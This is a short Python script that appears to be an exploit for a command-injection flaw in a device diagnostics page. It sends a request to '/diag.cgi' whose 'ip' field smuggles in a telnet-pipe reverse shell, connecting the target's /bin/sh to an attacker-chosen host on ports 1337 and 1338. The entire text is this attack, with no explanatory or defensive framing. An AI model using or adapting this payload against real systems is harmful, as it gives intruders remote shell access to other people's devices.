import requests
def run(target, host):
    cmd = "telnet " + host + " 1337 | /bin/sh | telnet " + host + " 1338"
    requests.post(target + "/diag.cgi", data={"ip": cmd})
